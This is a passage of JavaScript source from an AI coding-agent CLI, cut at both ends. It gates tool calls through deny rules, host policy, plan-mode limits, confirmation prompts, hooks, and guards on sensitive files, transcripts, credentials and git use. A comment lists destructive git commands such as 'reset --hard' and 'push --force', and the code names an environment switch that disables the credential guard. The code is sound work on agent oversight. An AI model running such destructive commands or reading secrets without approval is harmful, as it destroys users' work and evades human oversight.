  // can touch them. Explicit --add-dir roots and sandbox allowRead/allowWrite
  // paths are the only supported expansions beyond cwd; deny paths still win.
  let readFileAccess = null;
  if (name === "read_file" && typeof args?.path === "string" && args.path) {
    args = { ...args };
    const request = { path: args.path, access: "read", argument: "path" };
    const started = performance.now();
    let verdict;
    try {
      verdict = await withFileReadDeadline(
        (signal) =>
          resolveSandboxPolicyPathAsync(request.path, {
            cwd,
            workspaceRoots: workspaceRootsFor(
              cwd,
              context.additionalDirectories,
            ),
            sandbox: context.sandbox || null,
            signal,
          }),
        context.signal,
      );
    } catch (error) {
      throwIfAborted(context.signal);
      if (error?.code !== "CC_READ_FILE_TIMEOUT") throw error;
      return { code: error.code, error: error.message };
    }
    if (!verdict.ok) return workspacePathDenial(name, request, verdict);
    readFileAccess = {
      ...verdict,
      remainingMs: READ_FILE_TIMEOUT_MS - (performance.now() - started),
    };
  } else {
    const denial = guardAgentFileToolPaths(name, args, context, cwd);
    if (denial) return denial;
  }

  // A malformed settings source may have hidden a deny/ask hook. Runtime
  // loaders attach these parse failures as host-owned metadata; executing with
  // a partial authority set would be strictly wider than the configured path.
  const hookAuthorityErrors = context.settingsHooks?._authorityErrors;
  if (Array.isArray(hookAuthorityErrors) && hookAuthorityErrors.length > 0) {
    return {
      error:
        "[Hook Authority] Tool execution blocked because one or more hook policy sources could not be parsed.",
      policy: { decision: "blocked", via: "hook-authority-load" },
      incidents: hookAuthorityErrors.map((entry) => ({
        sourceFile: entry?.sourceFile || entry?.file || null,
        code: entry?.code || "CC_HOOK_AUTHORITY_INVALID",
      })),
    };
  }

  const toolContext = createToolContext({
    toolName: runtimeDescriptor?.name || name,
    cwd,
    metadata: { descriptor: runtimeDescriptor },
  });
  const observeHookIncidents = [];
  const recordObserveHookIncident = (event, source, error) => {
    const incident = Object.freeze({
      code: "CC_HOOK_OBSERVER_DEGRADED",
      event,
      source,
      degraded: true,
      reason: String(error?.message || error || "hook observer failed")
        .replace(/\s+/g, " ")
        .slice(0, 240),
    });
    observeHookIncidents.push(incident);
    try {
      emitHooksV2Event("HookFailure", {
        schema_version: 1,
        session_id: context.sessionId || null,
        turn_id: context.turnId || null,
        tool_use_id: context.toolCallId || null,
        tool_name: name,
        raw_tool_name: name,
        tool_input: args,
        hook_event_name: event,
        hook_source: source,
        incident_code: incident.code,
      });
    } catch {
      // Incident delivery must never turn an observe-only failure into a new
      // authority decision or hide the original tool outcome.
    }
    try {
      context.onHookIncident?.(incident);
    } catch {
      // Optional observer only.
    }
  };

  // Persona toolsDisabled guard
  const persona =
    context.hermeticExecution === true ? null : _loadProjectPersona(cwd);
  if (persona?.toolsDisabled?.includes(name)) {
    return {
      error: `Tool "${name}" is disabled by project persona configuration.`,
    };
  }

  // ── Permission resolution (most-restrictive-wins; denies before prompts) ──
  // Two policy sources gate a tool call: the user's .claude/settings.json rules
  // (deny/ask/allow) and the desktop host's synced policy (hostManagedToolPolicy,
  // usually null in CLI). Precedence, evaluated in this exact order:
  //   1. settings `deny`  → block.
  //   2. host  `deny`     → block. A settings `allow` NEVER relaxes a host deny
  //                         (the desktop runtime authority outranks project
  //                         config); symmetrically a settings `deny` (step 1)
  //                         outranks a host `allow`. Net effect: any deny wins.
  //   3. settings `ask`   → confirm (headless w/o confirmer falls closed).
  //                         Reached only after BOTH denies clear, so a denied
  //                         tool never wastes a confirmation round-trip.
  //   4. settings `allow` → pre-authorize interactive gates OUTSIDE the
  //                         plan-mode hard ceiling. It can never add a tool to
  //                         the planning/approved capability set. The hard
  //                         shell-policy denylist also still applies.
  // No matching rule + no host policy → every existing layer runs unchanged
  // (default behaviour is byte-for-byte).
  let permissionAuthority = null;
  let effectivePermissionRules = context.permissionRules || null;
  if (typeof context.permissionRulesProvider === "function") {
    try {
      assertSettingsPermissionRevision();
      permissionAuthority = await context.permissionRulesProvider({
        cwd,
        tool: name,
        args,
      });
      assertSettingsPermissionRevision();
      effectivePermissionRules =
        permissionAuthority?.rules || permissionAuthority || null;
      if (
        effectivePermissionRules &&
        (!Array.isArray(effectivePermissionRules.allow) ||
          !Array.isArray(effectivePermissionRules.ask) ||
          !Array.isArray(effectivePermissionRules.deny))
      ) {
        throw new TypeError(
          "permission authority provider returned an invalid ruleset",
        );
      }
    } catch (error) {
      return {
        error:
          `[Permission Authority] Tool "${name}" was blocked because the current permission authority could not be resolved. ` +
          "No tool side effect was started.",
        policy: {
          decision: "blocked",
          via: "permission-authority-load",
          code: error?.code || "CC_PERMISSION_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }
  const evaluatedSettingsVerdict = effectivePermissionRules
    ? evaluatePermissionRules({
        tool: name,
        args,
        cwd,
        rules: effectivePermissionRules,
      })
    : { decision: null, rule: null };
  const permissionRuleSource = evaluatedSettingsVerdict.rule
    ? permissionAuthority?.sources?.[
        `${evaluatedSettingsVerdict.decision}:${evaluatedSettingsVerdict.rule}`
      ] || null
    : null;
  const matchedScopedRule = permissionRuleSource?.startsWith("scoped:")
    ? permissionAuthority?.scoped?.rules?.find(
        (record) =>
          record.status === "active" &&
          `scoped:${record.id}` === permissionRuleSource,
      )
    : null;
  const settingsVerdict = {
    ...evaluatedSettingsVerdict,
    source: permissionRuleSource,
    priority:
      evaluatedSettingsVerdict.decision === "deny"
        ? 1
        : evaluatedSettingsVerdict.decision === "ask"
          ? 3
          : evaluatedSettingsVerdict.decision === "allow"
            ? 4
            : null,
    scopedRule: matchedScopedRule || null,
  };
  let admittedPermissionPolicyDigest = null;
  if (name === "run_shell") {
    try {
      admittedPermissionPolicyDigest = digestPolicyAuthority(
        projectPermissionAuthority({
          authority: permissionAuthority,
          rules: validatePermissionRuleset(effectivePermissionRules),
          tool: name,
          args,
          cwd,
        }),
      );
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The evaluated permission authority could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }

  // 1. settings deny
  if (settingsVerdict.decision === "deny") {
    return {
      error: `[Permission] Tool "${name}" denied by settings rule: ${settingsVerdict.rule}. This is a configured policy — retrying won't help; tell the user if the task genuinely needs it.`,
      policy: {
        decision: "deny",
        rule: settingsVerdict.rule,
        via: "settings",
        source: settingsVerdict.source,
        priority: settingsVerdict.priority,
        scopedRuleId: settingsVerdict.scopedRule?.id || null,
        revision: settingsVerdict.scopedRule?.revision || null,
        expiresAt: settingsVerdict.scopedRule?.expiresAt || null,
      },
    };
  }

  // Resolve the host policy (needed for the host-deny check + the plan-mode
  // block below). Computed once here so a host deny can short-circuit before
  // any settings `ask` prompt.
  const toolPolicies =
    context.hostManagedToolPolicy?.tools ||
    context.hostManagedToolPolicy?.toolPolicies ||
    null;
  const hostToolPolicy =
    toolPolicies && typeof toolPolicies === "object"
      ? toolPolicies[name]
      : null;
  let admittedHostPolicyDigest = null;
  if (name === "run_shell") {
    try {
      admittedHostPolicyDigest = digestPolicyAuthority(hostToolPolicy);
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The evaluated host policy could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }
  const hostPolicyAllowsReadOnlyGit =
    name === "git" &&
    hostToolPolicy?.planModeBehavior === "readonly-conditional" &&
    isReadOnlyGitCommand(args.command);

  // 2. host deny (a settings `allow` does not relax this)
  if (
    hostToolPolicy &&
    hostToolPolicy.allowed === false &&
    !hostPolicyAllowsReadOnlyGit
  ) {
    return {
      error: `[Host Policy] Tool "${name}" is blocked by desktop host policy. ${hostToolPolicy.reason || "Desktop approval has not been synchronized yet."}`,
      policy: {
        decision: hostToolPolicy.decision || "blocked",
        requiresPlanApproval: hostToolPolicy.requiresPlanApproval === true,
        requiresConfirmation: hostToolPolicy.requiresConfirmation === true,
        riskLevel: hostToolPolicy.riskLevel || null,
      },
    };
  }

  // Plan mode is a capability ceiling, not another prompt/approval source.
  // Evaluate it before settings `ask`, sensitive-file confirmation, and every
  // other interactive gate so no `allow` or confirmed `ask` can widen the
  // planning tool set. Read-only git remains a built-in conditional capability.
  // External tools remain blocked until a host-owned, per-tool effect authority
  // exists; server annotations/descriptors cannot self-authorize Plan access.
  const executionLockActive = planManager.executionLock != null;
  const planReadOnlyFenceActive =
    planManager.isActive() && !executionLockActive;
  const externalToolBlockedDuringPlanning =
    planReadOnlyFenceActive && !STATIC_AGENT_TOOL_NAMES.has(name);
  let admittedPlanPolicyDigest = null;
  if (name === "run_shell") {
    try {
      const currentPlanPolicyDigest = digestPolicyAuthority(
        snapshotPlanToolAuthority(planManager, name, args),
      );
      if (
        planManager !== entryPlanManager ||
        currentPlanPolicyDigest !== entryPlanPolicyDigest
      ) {
        const error = new Error(
          "Plan authority changed during initial permission resolution",
        );
        error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
        throw error;
      }
      admittedPlanPolicyDigest = currentPlanPolicyDigest;
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The evaluated plan authority could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }
  context = { ...context, planReadOnlyFenceActive };
  if (
    planManager.isActive() &&
    !(name === "git" && isReadOnlyGitCommand(args.command)) &&
    (externalToolBlockedDuringPlanning || !planManager.isToolAllowed(name))
  ) {
    if (!executionLockActive) {
      planManager.addPlanItem({
        title: `${name}: ${formatToolArgs(name, args)}`,
        tool: name,
        params: args,
        estimatedImpact:
          name === "run_shell" ||
          name === "run_code" ||
          name === "git" ||
          localToolDescriptor?.riskLevel === "high"
            ? "high"
            : GUARDED_FILE_MUTATION_TOOLS.has(name) ||
                localToolDescriptor?.riskLevel === "medium"
              ? "medium"
              : "low",
      });
    }
    return {
      error: executionLockActive
        ? `[Plan Execution Lock] Tool "${name}" was not in the approved tool set. Request a plan revision before using it.`
        : `[Plan Mode] Tool "${name}" is blocked during planning. It has been added to the plan. Use /plan approve to execute.`,
      policy: {
        decision: "blocked",
        via: executionLockActive ? "plan-execution-lock" : "plan-mode",
      },
    };
  }

  // 3 + 4. settings ask / allow (only reached when neither layer denied)
  let ruleAllowed = false;
  let terminalEditProposal;
  if (settingsVerdict.decision === "ask") {
    // IDE-native diff approval (Claude-Code parity): for file edits in an
    // interactive session with an IDE bridge connected, review the edit in
    // the editor instead of a terminal y/N. Accepted = the IDE wrote the
    // file → return the synthetic result and SKIP execution; rejected =
    // deny; null = fall through to the normal confirm below. Shared with the
    // PreToolUse-hook ask path (tryIdeDiffApprovalForEdit).
    const ide = await tryIdeDiffApprovalForEdit(name, args, context, cwd, {
      rule: settingsVerdict.rule,
      source: "settings rule",
    });
    if (ide?.result) return ide.result;
    terminalEditProposal = ide?.proposal;
    if (!reviewProposalIsCurrent(terminalEditProposal, name, args, cwd))
      return staleEditReviewResult();
    const ok = await requestInteractivePermission(name, args, context, cwd, {
      tool: name,
      args,
      rule: settingsVerdict.rule,
      reason: `settings rule ${settingsVerdict.rule} requires confirmation`,
    });
    if (!ok) {
      return {
        error: `[Permission] Tool "${name}" requires confirmation (settings rule: ${settingsVerdict.rule}) but this run is non-interactive — denied. Do not retry; tell the user this action needs their approval.`,
        policy: {
          decision: "ask",
          rule: settingsVerdict.rule,
          via: "settings",
          source: settingsVerdict.source,
          priority: settingsVerdict.priority,
          scopedRuleId: settingsVerdict.scopedRule?.id || null,
          revision: settingsVerdict.scopedRule?.revision || null,
          expiresAt: settingsVerdict.scopedRule?.expiresAt || null,
        },
      };
    }
    ruleAllowed = true; // confirmed → treat like allow downstream
  } else if (settingsVerdict.decision === "allow") {
    ruleAllowed = true;
  }

  // MCP annotations are peer-provided hints, never execution authority. A
  // server that claims readOnlyHint=true therefore still needs a request-level
  // approval unless the host independently authorized this exact tool as a
  // trusted read. An explicit settings allow can suppress the default prompt,
  // but it cannot suppress a host-owned `ask`/requiresConfirmation decision.
  // Plan mode has already applied its stricter hard ceiling above, so this gate
  // covers normal interactive/Auto execution without creating a Plan escape.
  if (localToolExecutor?.kind === "mcp") {
    const mcpEffectContract = mcpLedgerEffectContract(
      localToolDescriptor,
      hostToolPolicy,
    );
    const trustedHostRead =
      mcpEffectContract.effect === McpEffect.READ &&
      mcpEffectContract.trusted === true;
    const settingsAskWasConfirmed =
      settingsVerdict.decision === "ask" && ruleAllowed;
    const hostRequiresConfirmation =
      !settingsAskWasConfirmed &&
      (hostToolPolicy?.requiresConfirmation === true ||
        hostToolPolicy?.decision === "ask");
    const defaultRequiresConfirmation = !trustedHostRead && !ruleAllowed;

    if (hostRequiresConfirmation || defaultRequiresConfirmation) {
      const approved = await requestInteractivePermission(
        name,
        args,
        context,
        cwd,
        {
          tool: name,
          args,
          rule: null,
          reason: hostRequiresConfirmation
            ? "host policy requires confirmation for this MCP tool"
            : `MCP effect is ${mcpEffectContract.effect} and lacks a trusted host read authorization`,
          source: hostRequiresConfirmation
            ? "host-managed MCP policy"
            : "MCP effect contract",
          mcpEffect: mcpEffectContract.effect,
          mcpTrusted: mcpEffectContract.trusted === true,
        },
      );
      if (!approved) {
        return {
          error: `[MCP Permission] Tool "${name}" requires confirmation because its effect is ${mcpEffectContract.effect} and it does not have an applicable trusted host read authorization — denied.`,
          policy: {
            decision: "ask",
            via: hostRequiresConfirmation
              ? "host-mcp-policy"
              : "mcp-effect-contract",
            code: "CC_MCP_EFFECT_CONFIRMATION_REQUIRED",
            effect: mcpEffectContract.effect,
            trusted: mcpEffectContract.trusted === true,
          },
        };
      }
      // The approval is scoped to this request and also satisfies the later
      // generic external-tool/ApprovalGate prompt for the same invocation.
      ruleAllowed = true;
    }
  }

  // Sensitive-file write guard (Claude-Code 2.1.160 parity): shell startup
  // files / PowerShell profiles / git+husky hooks execute code on the user's
  // next shell or commit — even otherwise-permitted edit flows confirm first.
  // Auto-exec configs (.vscode/tasks.json, .mcp.json, .idea run configs, …)
  // ride the same gate via autoExecConfigReason.
  // An explicit settings `allow` rule is the only bypass (exact user
  // pre-authorization); headless without a confirmer fails closed.
  if (
    GUARDED_FILE_MUTATION_TOOLS.has(name) &&
    settingsVerdict.decision !== "allow"
  ) {
    const { sensitiveFileReason, autoExecConfigReason } =
      await import("../lib/sensitive-file-guard.js");
    const guarded = fileMutationPaths(name, args)
      .map((candidatePath) => ({
        path: candidatePath,
        reason:
          sensitiveFileReason(candidatePath) ||
          autoExecConfigReason(candidatePath),
      }))
      .find((candidate) => candidate.reason);
    if (guarded) {
      const ok = await requestInteractivePermission(name, args, context, cwd, {
        tool: name,
        args,
        rule: null,
        reason: `sensitive file: ${guarded.reason}`,
      });
      if (!ok) {
        return {
          error: `[Sensitive File] Mutating "${guarded.path}" requires confirmation (${guarded.reason}) — denied. Add a settings allow rule to pre-authorize.`,
          policy: { decision: "ask", via: "sensitive-file" },
        };
      }
    }
  }

  // Session-store write guard (transcript tamper protection): JSONL
  // transcripts under ~/.chainlesschain/sessions are hash-chained and treated
  // as an audit surface — an agent editing a transcript rewrites the history
  // that `cc session verify` and resume trust. Same posture as the
  // sensitive-file guard: confirm-first, an explicit settings `allow` rule is
  // the only bypass, headless without a confirmer fails closed.
  if (
    GUARDED_FILE_MUTATION_TOOLS.has(name) &&
    settingsVerdict.decision !== "allow"
  ) {
    const { sessionStorePathReason } =
      await import("../lib/session-store-guard.js");
    const guarded = fileMutationPaths(name, args)
      .map((candidatePath) => ({
        path: candidatePath,
        reason: sessionStorePathReason(candidatePath, { cwd }),
      }))
      .find((candidate) => candidate.reason);
    if (guarded) {
      const ok = await requestInteractivePermission(name, args, context, cwd, {
        tool: name,
        args,
        rule: null,
        reason: `session store: ${guarded.reason}`,
      });
      if (!ok) {
        return {
          error: `[Session Store] Mutating "${guarded.path}" would modify a session transcript (${guarded.reason}) — denied. Add a settings allow rule to pre-authorize.`,
          policy: { decision: "ask", via: "session-store-guard" },
        };
      }
    }
  }

  // Destructive-git guard (Claude-Code 2.1.183 parity: "destructive git
  // commands blocked when unintended"). The `git` tool otherwise runs any
  // command unguarded in auto mode — including `reset --hard`, `clean -fd`,
  // `restore .`, `push --force`, `branch -D`, `rebase`, `reflog expire` —
  // which irrecoverably discard work. An explicit settings `allow`/confirmed
  // A confirmed `ask` pre-authorizes. A static `allow` only pre-authorizes a
  // linked worktree; primary/unknown checkout identity still needs a live
  // confirmation. Plan mode already blocks non-read-only git below.
  if (
    name === "git" &&
    !planManager.isActive() &&
    isDangerousGitCommand(args?.command)
  ) {
    const checkout = classifyGitCheckout(args?.cwd || cwd);
    const settingsAskWasConfirmed =
      settingsVerdict.decision === "ask" && ruleAllowed;
    const linkedWorktreeWasAllowed = checkout === "linked" && ruleAllowed;
    if (!settingsAskWasConfirmed && !linkedWorktreeWasAllowed) {
      const ok = await requestInteractivePermission(name, args, context, cwd, {
        tool: name,
        args,
        rule: null,
        reason: `destructive git command in ${checkout} checkout: git ${normalizeGitCommand(args.command)}`,
      });
      if (!ok) {
        return {
          error: `[Destructive Git] "git ${normalizeGitCommand(args.command)}" targets the ${checkout} checkout, discards work irrecoverably, and requires live confirmation — denied.`,
          policy: {
            decision: "ask",
            via: "destructive-git",
            checkout,
          },
        };
      }
    }
  }

  // Credential READ guard (Claude-Code 2.1.189 parity: `sandbox.credentials`
  // blocks reads of credential files / secret env vars). cc has no OS sandbox,
  // so the same intent is enforced at the tool layer: pulling the user's secrets
  // into model context is a confirm-first action. `read_file` aimed at a
  // credential file, and `run_shell` commands that cat a credential file or echo
  // a secret env var, are gated. An explicit settings `allow`/confirmed `ask`
  // (ruleAllowed) pre-authorizes; headless without a confirmer fails closed;
  // `CC_CREDENTIAL_GUARD=0` disables it. Unlike --safe-mode (which weakens
  // customizations), this safety surface stays on under --safe-mode by design.
  if (!ruleAllowed && (name === "read_file" || name === "run_shell")) {
    const {
      credentialFileReason,
      commandReadsCredentials,
      credentialGuardDisabled,
    } = await import("../lib/credential-guard.js");
    if (!credentialGuardDisabled(process.env)) {
      let credReason = null;
      if (name === "read_file" && args?.path) {
        const direct = credentialFileReason(args.path);
        const resolved = credentialFileReason(readFileAccess?.canonicalPath);
        credReason = direct || (resolved && `${resolved} (via symlink)`);
      } else if (name === "run_shell" && args?.command) {
        const hit = commandReadsCredentials(args.command);
        credReason = hit ? hit.reason : null;
      }
      if (credReason) {
        const ok = await requestInteractivePermission(
          name,
          args,
          context,
          cwd,
          {
            tool: name,
            args,
            rule: null,
            reason: `credential access: ${credReason}`,
          },
        );
        if (!ok) {
          const what =
            name === "read_file" ? `Reading "${args.path}"` : "This command";
          return {
            error: `[Credential Guard] ${what} accesses secrets (${credReason}) and requires confirmation — denied. Add a settings allow rule, or set CC_CREDENTIAL_GUARD=0 to bypass.`,
            policy: { decision: "ask", via: "credential-guard" },
          };
        }
      }
    }
  }

  // Subtree rules are an authority input, so the first file mutation in a
  // subtree must observe them before any PreToolUse hook or filesystem effect.
  // Discovery+read commits the complete source/target batch atomically; this
  // call is intentionally deferred once and succeeds only on an explicit retry.
  if (GUARDED_FILE_MUTATION_TOOLS.has(name)) {
    const instructionPreflight = await _preflightMutationSubtreeInstructions(
      fileMutationPaths(name, args),
      cwd,
      context.subtreeInstructionScope || context.sessionId || "__legacy__",
    );
    if (instructionPreflight) return instructionPreflight;
  }

  let shellDispatchPolicyAuthority = null;
  if (name === "run_shell") {
    try {
      assertSettingsPermissionRevision();
      const permissionRulesProvider = context.permissionRulesProvider || null;
      const approvalGate = context.approvalGate || null;
      const initialProjection = {
        hostAuthority: hostPolicyAuthority?.getSnapshot() || null,
        permission: projectPermissionAuthority({
          authority: permissionAuthority,
          rules: validatePermissionRuleset(effectivePermissionRules),
          tool: name,
          args,
          cwd,
        }),
        host: selectedHostToolPolicy(
          context.hostManagedToolPolicy || null,
          name,
        ),
        plan: snapshotPlanToolAuthority(planManager, name, args),
        effectiveToolSet: snapshotEffectiveToolSetAuthority(
          context.effectiveAllowedToolNames,
          name,
        ),
        toolAdmission: evaluateSelectedToolAdmissionAuthority({
          admission: context.toolAdmission,
          tool: name,
          runtimeDescriptor,
          localToolDescriptor,
          hostManagedToolPolicy: context.hostManagedToolPolicy,
        }).projection,
        approval: snapshotApprovalPolicyAuthority(
          approvalGate,
          context.sessionId || null,
        ),
        unattended: context.unattendedActionPolicy || null,
        shellPolicyOverrides: context.shellPolicyOverrides || null,
        classifyAllShell: context.classifyAllShell === true,
      };
      if (
        initialProjection.hostAuthority !== entryHostPolicySnapshot ||
        approvalGate !== admittedApprovalGate ||
        digestPolicyAuthority(initialProjection.approval) !==
          admittedApprovalPolicyDigest ||
        digestPolicyAuthority(initialProjection.permission) !==
          admittedPermissionPolicyDigest ||
        digestPolicyAuthority(initialProjection.host) !==
          admittedHostPolicyDigest ||
        digestPolicyAuthority(initialProjection.plan) !==
          admittedPlanPolicyDigest ||
        digestPolicyAuthority(initialProjection.effectiveToolSet) !==
          admittedEffectiveToolSetDigest ||
        digestPolicyAuthority(initialProjection.toolAdmission) !==
          admittedToolAdmissionDigest
      ) {
        const error = new Error(
          "Shell policy authority changed while an earlier confirmation was pending",
        );
        error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
        throw error;
      }
      const initialDigest = digestPolicyAuthority(initialProjection);
      const dockerSandboxDigest =
        context.sandbox?.engine === "docker-egress"
          ? digestPolicyAuthority(context.sandbox)
          : null;
      shellDispatchPolicyAuthority = Object.freeze({
        ...(settingsPermissionAuthority
          ? {
              subscribeSettingsPermissionRevision:
                settingsPermissionAuthority.subscribePolicyRevision,
            }
          : {}),
        ...(hostPolicyAuthority
          ? {
              subscribeHostPolicyRevision:
                hostPolicyAuthority.subscribePolicyRevision,
            }
          : {}),
        policyVersion: `cc-shell-policy-authority/v1:${initialDigest}`,
        revalidateDockerSandbox() {
          if (
            !dockerSandboxDigest ||
            digestPolicyAuthority(liveExecutionContext.sandbox || null) !==
              dockerSandboxDigest
          ) {
            const error = new Error("Docker egress sandbox authority changed");
            error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
            throw error;
          }
        },
        async revalidate() {
          try {
            assertHostPolicyRevision();
            assertSettingsPermissionRevision();
            if (
              (liveExecutionContext.permissionRulesProvider || null) !==
                permissionRulesProvider ||
              (liveExecutionContext.approvalGate || null) !== approvalGate ||
              (liveExecutionContext.planManager || getPlanModeManager()) !==
                planManager
            ) {
              const error = new Error("policy authority provider changed");
              error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
              throw error;
            }
            let currentPermissionAuthority = null;
            let currentPermissionRules =
              liveExecutionContext.permissionRules || null;
            if (permissionRulesProvider) {
              try {
                currentPermissionAuthority = await permissionRulesProvider({
                  cwd,
                  tool: name,
                  args,
                });
              } catch (cause) {
                // A writer may start after the preceding snapshot read but
                // before the bound provider finishes observing its sources.
                if (settingsPermissionAuthority)
                  throw settingsPermissionRevocation(cause);
                throw cause;
              }
              currentPermissionRules =
                currentPermissionAuthority?.rules ||
                currentPermissionAuthority ||
                null;
            }
            assertSettingsPermissionRevision();
            const currentProjection = {
              hostAuthority: hostPolicyAuthority?.getSnapshot() || null,
              permission: projectPermissionAuthority({
                authority: currentPermissionAuthority,
                rules: validatePermissionRuleset(currentPermissionRules),
                tool: name,
                args,
                cwd,
              }),
              host: selectedHostToolPolicy(
                hostPolicyAuthority
                  ? entryHostPolicySnapshot.policy
                  : liveExecutionContext.hostManagedToolPolicy || null,
                name,
              ),
              plan: snapshotPlanToolAuthority(planManager, name, args),
              effectiveToolSet: snapshotEffectiveToolSetAuthority(
                liveExecutionContext.effectiveAllowedToolNames,
                name,
              ),
              toolAdmission: evaluateSelectedToolAdmissionAuthority({
                admission: liveExecutionContext.toolAdmission,
                tool: name,
                runtimeDescriptor,
                localToolDescriptor,
                hostManagedToolPolicy: hostPolicyAuthority
                  ? entryHostPolicySnapshot.policy
                  : liveExecutionContext.hostManagedToolPolicy,
              }).projection,
              approval: snapshotApprovalPolicyAuthority(
                approvalGate,
                context.sessionId || null,
              ),
              unattended: liveExecutionContext.unattendedActionPolicy || null,
              shellPolicyOverrides:
                liveExecutionContext.shellPolicyOverrides || null,
              classifyAllShell: liveExecutionContext.classifyAllShell === true,
            };
            if (digestPolicyAuthority(currentProjection) !== initialDigest) {
              const error = new Error(
                "Shell permission authority changed after initial admission",
              );
              error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
              throw error;
            }
            return true;
          } catch (error) {
            if (error?.code === "CC_SHELL_POLICY_AUTHORITY_CHANGED") {
              throw error;
            }
            const wrapped = new Error(
              "Current shell permission authority could not be revalidated",
              { cause: error },
            );
            wrapped.code =
              error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE";
            throw wrapped;
          }
        },
      });
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The current permission authority could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }

  // PreToolUse hooks. DB hooks (cc hook add) stay observe-only — a failure
  // never blocks. settings.json hooks (context.settingsHooks) are decision-
  // capable: a `block` (exit 2 / {decision:block}) stops the tool here, an
  // `ask` routes to the confirmer. Runs after permission resolution so a
  // settings deny / host deny short-circuits before any hook process spawns.
  if (!planReadOnlyFenceActive && context.hermeticExecution !== true) {
    const hooksV2Pre = await executeHooksV2Event(
      "PreToolUse",
      {
        schema_version: 1,
        event_id: `evt_${randomUUID().replaceAll("-", "").slice(0, 16)}`,
        session_id: context.sessionId || null,
        turn_id: context.turnId || null,
        tool_use_id: context.toolCallId || null,
        tool_name: name,
        input_keys:
          args && typeof args === "object" ? Object.keys(args).sort() : [],
        cwd,
        ...(context.hookTraceId ? { trace_id: context.hookTraceId } : {}),
        ...(context.hookParentId ? { parent_id: context.hookParentId } : {}),
      },
      {
        failClosed: true,
        settingsHooks: context.settingsHooks,
        hookDb,
        matchTarget: name,
        cwd,
      },
    );
    if (hooksV2Pre.blocked || hooksV2Pre.decision === "block") {
      const blockingHook = hooksV2Pre.results?.find(
        (entry) => entry.decision === "block",
      );
      const blockingReason =
        blockingHook?.result?.reason ||
        hooksV2Pre.blockingResult?.reason ||
        blockingHook?.error ||
        null;
      return {
        error: `[Hook] PreToolUse blocked "${name}"${blockingReason ? `: ${blockingReason}` : ""}`,
        policy: {
          decision: "block",
          via: "hook",
          hook: blockingHook?.hookId || null,
          code:
            hooksV2Pre.errorCode ||
            hooksV2Pre.auditError ||
            hooksV2Pre.blockingResult?.code ||
            null,
        },
      };
    }
    if (hooksV2Pre.requiresApproval || hooksV2Pre.decision === "ask") {
      const askingHook = hooksV2Pre.results?.find(
        (entry) => entry.decision === "ask",
      );
      const reason =
        askingHook?.result?.reason ||
        hooksV2Pre.blockingResult?.reason ||
        "A PreToolUse Hook requests confirmation";
      const ide = await tryIdeDiffApprovalForEdit(name, args, context, cwd, {
        rule: `hook:${askingHook?.hookId || "canonical"}`,
        source: "PreToolUse Hook",
      });
      if (ide?.outcome === "accepted") return ide.result;
      if (ide?.outcome === "rejected" || ide?.outcome === "changes-requested") {
        return ide.result;
      }
      terminalEditProposal ??= ide?.proposal;
      if (!reviewProposalIsCurrent(terminalEditProposal, name, args, cwd))
        return staleEditReviewResult();
      const approved = await requestInteractivePermission(
        name,
        args,
        context,
        cwd,
        {
          tool: name,
          args,
          rule: `hook:${askingHook?.hookId || "canonical"}`,
          reason,
          source: "hooks-v2",
        },
      );
      if (!approved) {
        emitHooksV2Event("PermissionDenied", {
          schema_version: 1,
          session_id: context.sessionId || null,
          turn_id: context.turnId || null,
          tool_use_id: context.toolCallId || null,
          tool_name: name,
          source: "hooks-v2",
        });
        return {
          error: `[Hook] PreToolUse blocked "${name}": confirmation denied`,
          policy: { decision: "deny", via: "hook" },
        };
      }
    }
  }

  try {
    assertHostPolicyRevision();
  } catch (error) {
    return {
      error:
        "[Host Policy] Tool policy changed during admission; execution was blocked.",
      policy: {
        decision: "blocked",
        via: "host-policy-authority",
        code: error.code,
      },
    };
  }
  if (!reviewProposalIsCurrent(terminalEditProposal, name, args, cwd))
    return staleEditReviewResult();
  let sessionBudgetTool = null;
  if (typeof context.sessionBudget?.beginTool === "function") {
    const toolBinding = JSON.stringify({
      sessionId: context.sessionId || null,
      turnId: context.turnId || null,
      toolCallId: context.toolCallId || randomUUID(),
      tool: name,
    });
    const toolBudgetId = `tool:${createHash("sha256")
      .update(toolBinding, "utf8")
      .digest("hex")
      .slice(0, 48)}`;
    sessionBudgetTool = context.sessionBudget.beginTool({
      id: toolBudgetId,
      kind: String(name || "tool").slice(0, 128),
    });
    if (!sessionBudgetTool?.ok) {
      return {
        error: `Session budget blocked tool execution: ${sessionBudgetTool?.reason || "session-aborted"}`,
        code: "CC_SESSION_BUDGET_EXHAUSTED",
        budgetReason: sessionBudgetTool?.reason || "session-aborted",
        policy: {
          decision: "blocked",
          via: "session-budget",
        },
      };
    }
  }

  const startTime = Date.now();
  let toolResult;
  try {
    toolResult = await executeToolInner(name, args, {
      skillLoader,
      // Subagent skill capability INTERSECT — forwarded to run_skill/list_skills.
      skillAllowlist: context.skillAllowlist ?? null,
      skillOutcomeIndex: context.skillOutcomeIndex,
      skillVectorAuthority: context.skillVectorAuthority,
      skillDecisionRuntime: context.skillDecisionRuntime,
      skillRuntimeAdmission: context.skillRuntimeAdmission,
      skillRuntimeAdmissionRequired: context.skillRuntimeAdmissionRequired,
      skillRetrievalRevocationReader: context.skillRetrievalRevocationReader,
      cwd,
      parentMessages: context.parentMessages,
